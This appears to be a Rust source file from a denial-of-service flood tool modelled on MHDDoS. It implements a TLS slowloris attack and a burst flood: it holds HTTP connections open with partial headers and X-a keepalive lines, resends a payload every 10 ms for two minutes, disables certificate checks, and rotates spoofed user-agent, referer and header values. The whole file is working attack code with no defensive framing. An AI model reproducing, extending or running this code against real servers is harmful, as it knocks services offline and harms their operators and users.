//! TLS slowloris: complete handshake, then dribble an HTTP/1.1 request over application data.
//! Complexity: O(handshake) + O(duration / sleep) small writes; one FD per worker iteration.

use crate::error::{MhdosError, Result};
use crate::l7::run::payload::{build_raw_get_payload, http_host_value, pick};
use crate::stats::FloodStats;
use crate::L7Config;
use reqwest::Url;
use rustls::client::danger::{HandshakeSignatureValid, ServerCertVerified, ServerCertVerifier};
use rustls::pki_types::{CertificateDer, ServerName, UnixTime};
use rustls::{ClientConfig, DigitallySignedStruct, RootCertStore, SignatureScheme};
use std::fmt::Debug;
use std::sync::atomic::{AtomicBool, Ordering};
use std::sync::Arc;
use std::time::{Duration, Instant};
use tokio::io::{AsyncReadExt, AsyncWriteExt};
use tokio::net::TcpStream;
use tokio::time::sleep;
use tokio_rustls::TlsConnector;

#[derive(Debug)]
struct NoCertificateVerification;

impl ServerCertVerifier for NoCertificateVerification {
    fn verify_server_cert(
        &self,
        _end_entity: &CertificateDer<'_>,
        _intermediates: &[CertificateDer<'_>],
        _server_name: &ServerName<'_>,
        _ocsp_response: &[u8],
        _now: UnixTime,
    ) -> std::result::Result<ServerCertVerified, rustls::Error> {
        Ok(ServerCertVerified::assertion())
    }

    fn verify_tls12_signature(
        &self,
        _message: &[u8],
        _cert: &CertificateDer<'_>,
        _dss: &DigitallySignedStruct,
    ) -> std::result::Result<HandshakeSignatureValid, rustls::Error> {
        Ok(HandshakeSignatureValid::assertion())
    }

    fn verify_tls13_signature(
        &self,
        _message: &[u8],
        _cert: &CertificateDer<'_>,
        _dss: &DigitallySignedStruct,
    ) -> std::result::Result<HandshakeSignatureValid, rustls::Error> {
        Ok(HandshakeSignatureValid::assertion())
    }

    fn supported_verify_schemes(&self) -> Vec<SignatureScheme> {
        vec![
            SignatureScheme::RSA_PKCS1_SHA256,
            SignatureScheme::ECDSA_NISTP256_SHA256,
            SignatureScheme::RSA_PKCS1_SHA384,
            SignatureScheme::ECDSA_NISTP384_SHA384,
            SignatureScheme::RSA_PKCS1_SHA512,
            SignatureScheme::RSA_PSS_SHA256,
            SignatureScheme::RSA_PSS_SHA384,
            SignatureScheme::RSA_PSS_SHA512,
            SignatureScheme::ED25519,
            SignatureScheme::ED448,
        ]
    }
}

fn rustls_config(insecure_tls: bool) -> Result<Arc<ClientConfig>> {
    let mut config = if insecure_tls {
        ClientConfig::builder()
            .dangerous()
            .with_custom_certificate_verifier(Arc::new(NoCertificateVerification))
            .with_no_client_auth()
    } else {
        let mut roots = RootCertStore::empty();
        roots.extend(webpki_roots::TLS_SERVER_ROOTS.iter().cloned());
        ClientConfig::builder()
            .with_root_certificates(roots)
            .with_no_client_auth()
    };
    config.alpn_protocols = vec![b"http/1.1".to_vec()];
    Ok(Arc::new(config))
}

/// Slowloris over TLS: partial request line first, then header lines slowly, then `X-a` keepalives.
pub async fn slow_tls(
    target: &Url,
    cfg: &L7Config,
    stats: &FloodStats,
    running: &AtomicBool,
    deadline: Instant,
) -> Result<()> {
    let host = target
        .host_str()
        .ok_or_else(|| MhdosError::BadProxyLine("URL has no host".to_string()))?;
    let port = target.port_or_known_default().unwrap_or(443);
    let addr = format!("{host}:{port}");
    let tcp = TcpStream::connect(&addr).await?;

    let tls_cfg = rustls_config(cfg.insecure_tls)?;
    let connector = TlsConnector::from(tls_cfg);
    let sni = ServerName::try_from(host.to_string())
        .map_err(|_| MhdosError::BadProxyLine("invalid TLS server name (SNI)".to_string()))?;
    let mut stream = connector
        .connect(sni, tcp)
        .await
        .map_err(|e| MhdosError::BadProxyLine(format!("TLS handshake: {e}")))?;

    let authority = http_host_value(target);
    let path_qs = target.path();
    let query = target.query().map(|q| format!("?{q}")).unwrap_or_default();
    let path_and_query = format!("{path_qs}{query}");
    let http_ver = match fastrand::u8(0..3) {
        0 => "1.0",
        1 => "1.1",
        _ => "1.2",
    };

    let ua = pick(&cfg.useragents);
    let referer = format!(
        "{}{}",
        pick(&cfg.referers),
        urlencoding::encode(target.as_str())
    );
    let spoof = crate::util::spoof_header_block(&authority);

    let request_line = format!("GET {path_and_query} HTTP/{http_ver}\r\n");
    stream.write_all(request_line.as_bytes()).await?;
    stats.record_send(request_line.len() as u64);
    sleep(Duration::from_millis(50)).await;

    let header_chunks: [&str; 7] = [
        &format!("Host: {authority}\r\n"),
        "Accept-Encoding: gzip, deflate, br\r\n",
        "Accept-Language: en-US,en;q=0.9\r\n",
        "Cache-Control: max-age=0\r\n",
        "Connection: keep-alive\r\n",
        &format!("User-Agent: {ua}\r\n"),
        &format!("Referer: {referer}\r\n"),
    ];
    for chunk in header_chunks {
        if !running.load(Ordering::Relaxed) || Instant::now() >= deadline {
            return Ok(());
        }
        stream.write_all(chunk.as_bytes()).await?;
        stats.record_send(chunk.len() as u64);
        sleep(Duration::from_millis(40)).await;
    }

    for line in spoof.lines() {
        if line.is_empty() {
            continue;
        }
        if !running.load(Ordering::Relaxed) || Instant::now() >= deadline {
            return Ok(());
        }
        let l = format!("{}\r\n", line.trim_end());
        stream.write_all(l.as_bytes()).await?;
        stats.record_send(l.len() as u64);
        sleep(Duration::from_millis(35)).await;
    }

    // Intentionally omit final `\r\n` that would complete headers (slowloris).
    let keep_delay = Duration::from_secs_f64(f64::from(cfg.rpc) / 15.0);
    while running.load(Ordering::Relaxed) && Instant::now() < deadline {
        let mut one = [0_u8; 1];
        let n = stream.read(&mut one).await.unwrap_or(0);
        if n == 0 {
            break;
        }
        let keep = format!("X-a: {}\r\n", fastrand::u32(1..5000));
        stream.write_all(keep.as_bytes()).await?;
        stats.record_send(keep.len() as u64);
        sleep(keep_delay).await;
    }
    Ok(())
}

/// CFBUAM-style timing: one send, sleep ~5.01s, then burst until 120s wall clock from first send.
pub async fn cfbuam_tcp_tls(
    target: &Url,
    cfg: &L7Config,
    stats: &FloodStats,
    running: &AtomicBool,
    deadline: Instant,
) -> Result<()> {
    let host = target
        .host_str()
        .ok_or_else(|| MhdosError::BadProxyLine("URL has no host".to_string()))?;
    let port = target
        .port_or_known_default()
        .unwrap_or(if target.scheme() == "https" { 443 } else { 80 });
    let addr = format!("{host}:{port}");
    let authority = http_host_value(target);
    let path_qs = target.path();
    let query = target.query().map(|q| format!("?{q}")).unwrap_or_default();
    let path_and_query = format!("{path_qs}{query}");
    let http_ver = "1.1";
    let payload = build_raw_get_payload("GET", &path_and_query, http_ver, &authority, target, cfg);

    if target.scheme() == "https" {
        let tcp = TcpStream::connect(&addr).await?;
        let tls_cfg = rustls_config(cfg.insecure_tls)?;
        let connector = TlsConnector::from(tls_cfg);
        let sni = ServerName::try_from(host.to_string())
            .map_err(|_| MhdosError::BadProxyLine("invalid TLS server name (SNI)".to_string()))?;
        let mut stream = connector
            .connect(sni, tcp)
            .await
            .map_err(|e| MhdosError::BadProxyLine(format!("TLS handshake: {e}")))?;
        cfbuam_on_stream(&mut stream, &payload, stats, running, deadline).await
    } else {
        let mut stream = TcpStream::connect(&addr).await?;
        cfbuam_on_stream(&mut stream, &payload, stats, running, deadline).await
    }
}

async fn cfbuam_on_stream<S: AsyncReadExt + AsyncWriteExt + Unpin>(
    stream: &mut S,
    payload: &[u8],
    stats: &FloodStats,
    running: &AtomicBool,
    deadline: Instant,
) -> Result<()> {
    if !running.load(Ordering::Relaxed) || Instant::now() >= deadline {
        return Ok(());
    }
    stream.write_all(payload).await?;
    stats.record_send(payload.len() as u64);
    sleep(Duration::from_millis(5010)).await;

    let burst_deadline = Instant::now() + Duration::from_secs(120);
    while running.load(Ordering::Relaxed)
        && Instant::now() < deadline
        && Instant::now() < burst_deadline
    {
        stream.write_all(payload).await?;
        stats.record_send(payload.len() as u64);
        sleep(Duration::from_millis(10)).await;
    }
    Ok(())
}
